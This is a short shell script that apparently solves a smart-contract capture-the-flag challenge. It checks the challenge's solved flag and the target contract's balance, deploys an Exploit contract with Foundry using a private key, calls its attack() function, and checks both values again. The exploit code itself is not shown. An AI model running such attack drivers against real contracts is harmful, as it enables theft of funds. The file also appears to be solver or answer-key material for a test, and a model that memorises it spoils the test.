#!/bin/sh
set -e
. /app/instance.env

echo "Before:"
echo -n "isSolved = "
cast call "$SETUP" "isSolved()(bool)" --rpc-url "$RPC_URL"
TARGET=$(cast call "$SETUP" "TARGET()(address)" --rpc-url "$RPC_URL")
echo -n "target balance = "
cast balance "$TARGET" --rpc-url "$RPC_URL"

forge create src/Exploit.sol:Exploit \
  --rpc-url "$RPC_URL" \
  --private-key "$PRIVKEY" \
  --broadcast > /tmp/exploit-deploy.log 2>&1
EXPLOIT=$(awk '/Deployed to:/{print $3}' /tmp/exploit-deploy.log | tail -1)
echo "Exploit deployed at $EXPLOIT"

cast send "$EXPLOIT" "attack()" --rpc-url "$RPC_URL" --private-key "$PRIVKEY"

echo "After:"
echo -n "isSolved = "
cast call "$SETUP" "isSolved()(bool)" --rpc-url "$RPC_URL"
echo -n "target balance = "
cast balance "$TARGET" --rpc-url "$RPC_URL"
